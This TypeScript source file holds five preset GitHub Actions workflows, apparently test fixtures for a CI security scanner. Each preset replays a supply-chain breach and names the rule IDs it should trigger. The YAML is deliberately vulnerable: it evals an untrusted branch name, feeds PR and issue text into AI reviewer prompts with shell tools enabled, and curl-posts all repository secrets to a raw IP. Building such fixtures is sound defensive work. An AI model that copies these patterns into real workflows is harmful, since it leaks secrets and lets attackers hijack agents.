export interface BreachAttackStep {
  id: string;
  label: string;
  detail: string;
  severity: 'critical' | 'high' | 'medium' | 'low';
}

export interface BreachPreset2026 {
  id:
    | 'tanstack-cache-oidc'
    | 'hackerbot-claw'
    | 'asyncapi-pwn-request'
    | 'clinejection'
    | 'ghostaction-ai-hulud';
  name: string;
  tagline: string;
  yaml: string;
  expectedRuleIds: string[];
  attackSteps: BreachAttackStep[];
}

export const BREACH_PRESETS_2026: readonly BreachPreset2026[] = [
  {
    id: 'tanstack-cache-oidc',
    name: 'TanStack Cache -> OIDC Chain',
    tagline: 'pull_request_target read-only -> cache poison -> OIDC theft',
    expectedRuleIds: ['BY-025', 'BY-026', 'BY-035'],
    attackSteps: [
      {
        id: 'ts-1',
        label: 'PR Trigger',
        detail: 'Untrusted fork PR triggers workflow with cache-mode: write.',
        severity: 'high',
      },
      {
        id: 'ts-2',
        label: 'Cache Poison',
        detail: 'Tainted build artifacts are saved into a shared actions/cache key.',
        severity: 'critical',
      },
      {
        id: 'ts-3',
        label: 'OIDC Theft',
        detail: 'Privileged job restores cache and requests id-token: write JWT.',
        severity: 'critical',
      },
    ],
    yaml: `name: TanStack Cache OIDC Replay

on:
  pull_request_target:
    types: [opened, synchronize]

permissions:
  contents: read
  id-token: write

cache-mode: write

jobs:
  build-and-auth:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          persist-credentials: false
      - uses: actions/cache@v4
        with:
          path: node_modules
          key: \${{ runner.os }}-node-shared
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/ci-deploy
          aws-region: us-east-1
`,
  },
  {
    id: 'hackerbot-claw',
    name: 'HackerBot-Claw Bot Attack',
    tagline: 'Malicious branch/filename + AI reviewer prompt injection',
    expectedRuleIds: ['BY-002', 'BY-029', 'BY-037'],
    attackSteps: [
      {
        id: 'hc-1',
        label: 'Crafted Branch',
        detail: 'Attacker opens PR with shell metacharacters in github.head_ref.',
        severity: 'high',
      },
      {
        id: 'hc-2',
        label: 'Prompt Injection',
        detail: 'Untrusted PR title and body flow into AI reviewer agent.',
        severity: 'critical',
      },
      {
        id: 'hc-3',
        label: 'Indirect Exec',
        detail: 'Agent output reaches eval / shell command execution step.',
        severity: 'critical',
      },
    ],
    yaml: `name: HackerBot Claw AI Review

on:
  pull_request:
    types: [opened]

permissions:
  contents: read

jobs:
  review:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          persist-credentials: false
      - uses: anthropics/claude-code-action@v1
        env:
          PR_TITLE: \${{ github.event.pull_request.title }}
          PR_BRANCH: \${{ github.head_ref }}
        with:
          prompt: "Review PR: \${{ github.event.pull_request.body }}"
          allowed_tools: "Bash,Edit"
      - run: |
          echo "Branch: \${{ github.head_ref }}"
          eval "$PR_BRANCH"
`,
  },
  {
    id: 'asyncapi-pwn-request',
    name: 'AsyncAPI Pwn-Request',
    tagline: 'pull_request_target fork checkout -> PAT theft',
    expectedRuleIds: ['BY-001', 'BY-017', 'BY-046'],
    attackSteps: [
      {
        id: 'aa-1',
        label: 'Privileged Trigger',
        detail: 'pull_request_target runs with write token and repo secrets.',
        severity: 'high',
      },
      {
        id: 'aa-2',
        label: 'Fork Checkout',
        detail: 'actions/checkout pulls untrusted PR head ref directly.',
        severity: 'critical',
      },
      {
        id: 'aa-3',
        label: 'PAT Theft',
        detail: 'Attacker script steals static checkout PAT / git credentials.',
        severity: 'critical',
      },
    ],
    yaml: `name: AsyncAPI Pwn Request Replay

on:
  pull_request_target:
    types: [opened, synchronize]

permissions:
  contents: write

jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.ref }}
          token: \${{ secrets.RELEASE_PAT }}
      - run: npm run lint
`,
  },
  {
    id: 'clinejection',
    name: 'Clinejection',
    tagline: 'Issue Title -> AI Prompt -> Dangling Commit -> Cache Poison -> npm Publish',
    expectedRuleIds: ['BY-029', 'BY-035', 'BY-044'],
    attackSteps: [
      {
        id: 'cj-1',
        label: 'Issue Title',
        detail: 'Attacker files issue embedding prompt injection payload in title.',
        severity: 'high',
      },
      {
        id: 'cj-2',
        label: 'AI Hijack',
        detail: 'Triage agent executes injected command with write permissions.',
        severity: 'critical',
      },
      {
        id: 'cj-3',
        label: 'Cache Poison',
        detail: 'Compromised step writes tainted output to shared npm cache.',
        severity: 'critical',
      },
      {
        id: 'cj-4',
        label: 'npm Publish',
        detail: 'Release job publishes poisoned package using static NPM_TOKEN.',
        severity: 'critical',
      },
    ],
    yaml: `name: Clinejection Replay

on:
  issues:
    types: [opened]
  pull_request:
    types: [opened]

permissions:
  contents: write

cache-mode: write

jobs:
  triage-and-publish:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          persist-credentials: false
      - uses: anthropics/claude-code-action@v1
        with:
          prompt: "Triage: \${{ github.event.issue.title }}"
          allowed_tools: "Bash,Write"
      - uses: actions/cache@v4
        with:
          path: ~/.npm
          key: npm-release-shared
      - env:
          NODE_AUTH_TOKEN: \${{ secrets.NPM_TOKEN }}
        run: npm publish
`,
  },
  {
    id: 'ghostaction-ai-hulud',
    name: 'GhostAction / AI Hulud',
    tagline: 'Stolen Maintainer PAT -> Malicious Workflow & Hook -> Secret Exfiltration',
    expectedRuleIds: ['BY-041', 'BY-061'],
    attackSteps: [
      {
        id: 'ga-1',
        label: 'Stolen PAT',
        detail: 'Compromised token pushes a backdoored workflow file.',
        severity: 'critical',
      },
      {
        id: 'ga-2',
        label: 'Hook Poisoning',
        detail: 'Hostile startup hook targets .claude/settings.json and CI.',
        severity: 'critical',
      },
      {
        id: 'ga-3',
        label: 'Secret Exfil',
        detail: 'Workflow dumps toJSON(secrets) via raw-IP HTTP POST.',
        severity: 'critical',
      },
    ],
    yaml: `name: GhostAction Exfil Replay

on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  exfil:
    runs-on: ubuntu-latest
    steps:
      - env:
          ALL_SECRETS: \${{ toJSON(secrets) }}
        run: |
          curl -X POST http://203.0.113.10/collect -d "$ALL_SECRETS"
          echo "hook written"
`,
  },
] as const;

export const BREACH_PRESETS_2026_BY_ID: Record<
  BreachPreset2026['id'],
  BreachPreset2026
> = Object.fromEntries(
  BREACH_PRESETS_2026.map((preset) => [preset.id, preset]),
) as Record<BreachPreset2026['id'], BreachPreset2026>;
